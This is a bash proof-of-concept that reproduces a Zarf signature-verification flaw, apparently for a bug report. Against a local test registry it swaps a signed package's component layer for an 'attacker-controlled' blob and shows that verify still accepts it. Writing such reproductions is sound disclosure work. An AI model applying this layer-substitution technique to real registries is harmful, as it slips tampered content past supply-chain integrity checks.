#!/usr/bin/env bash
# Finding 1, broader variant (upstream #5798): replace a component layer's content in the registry.
# `zarf package verify oci://` only pulls metadata, so the modified component is never checked.
# Exit 0 = bug reproduced (verify accepts the modified package).
set -uo pipefail
ZARF=${ZARF:?}; PORT=${PORT:-5062}; REG=localhost:$PORT
W=$(mktemp -d); trap 'docker rm -f f1mreg >/dev/null 2>&1; rm -rf "$W"' EXIT; cd "$W"
docker run -d --rm --name f1mreg -p $PORT:5000 registry:3 >/dev/null; until curl -sf http://$REG/v2/ >/dev/null; do sleep .2; done
docker run --rm -u "$(id -u)" -e COSIGN_PASSWORD=pw -v "$PWD:/k" -w /k ghcr.io/sigstore/cosign/cosign:v2.6.1 generate-key-pair >/dev/null 2>&1 || { echo "keygen failed"; exit 2; }
mkdir pkg; echo a >pkg/a; echo b >pkg/b
cat >pkg/zarf.yaml <<Y
kind: ZarfPackageConfig
metadata: {name: demo, version: 0.0.1, architecture: amd64}
components:
  - {name: core,  required: true, files: [{source: a, target: $W/out/core.txt}]}
  - {name: extra, required: true, files: [{source: b, target: $W/out/extra.txt}]}
Y
$ZARF package create pkg -o . --confirm --skip-sbom --signing-key cosign.key --signing-key-pass pw -l error >/dev/null 2>&1
$ZARF package publish zarf-package-demo-amd64-0.0.1.tar.zst oci://$REG/p --plain-http -l error 2>/dev/null
M=$(curl -sf -H 'Accept: application/vnd.oci.image.index.v1+json' http://$REG/v2/p/demo/manifests/0.0.1 | jq -r '.manifests[0].digest')
curl -sf -H 'Accept: application/vnd.oci.image.manifest.v1+json' http://$REG/v2/p/demo/manifests/$M >m.json
# Push an arbitrary replacement blob and point the extra.tar layer at it.
echo "attacker-controlled content" >evil.bin; D=sha256:$(sha256sum evil.bin | cut -d' ' -f1); S=$(stat -c %s evil.bin)
LOC=$(curl -sf -D - -o /dev/null -X POST http://$REG/v2/p/demo/blobs/uploads/ | tr -d '\r' | awk -F': ' 'tolower($1)=="location"{print $2}')
case "$LOC" in http*) ;; *) LOC="http://$REG$LOC";; esac
curl -sf -X PUT -H 'Content-Type: application/octet-stream' --data-binary @evil.bin "$LOC&digest=$D" >/dev/null
jq -c --arg d "$D" --argjson s "$S" '(.layers[]|select(.annotations["org.opencontainers.image.title"]=="components/extra.tar")) |= (.digest=$d|.size=$s)' m.json >t.json
curl -sf -X PUT -H 'Content-Type: application/vnd.oci.image.manifest.v1+json' --data-binary @t.json http://$REG/v2/p/demo/manifests/modified >/dev/null
echo "--- verify of package with a replaced component layer (should fail):"
$ZARF package verify oci://$REG/p/demo:modified --key cosign.pub --plain-http -l error 2>&1 | sed 's/\x1b\[[0-9;]*m//g' | grep -v v1alpha1; V=${PIPESTATUS[0]}; echo "verify exit $V"
echo "--- deploy (full pull) of the same package:"
$ZARF package deploy oci://$REG/p/demo:modified --key cosign.pub --plain-http --confirm -l error 2>&1 | sed 's/\x1b\[[0-9;]*m//g' | grep -v v1alpha1 | tail -1; echo "deploy exit ${PIPESTATUS[0]}; deployed files: $(ls $W/out 2>/dev/null | tr '\n' ' ')"
[ $V -eq 0 ]
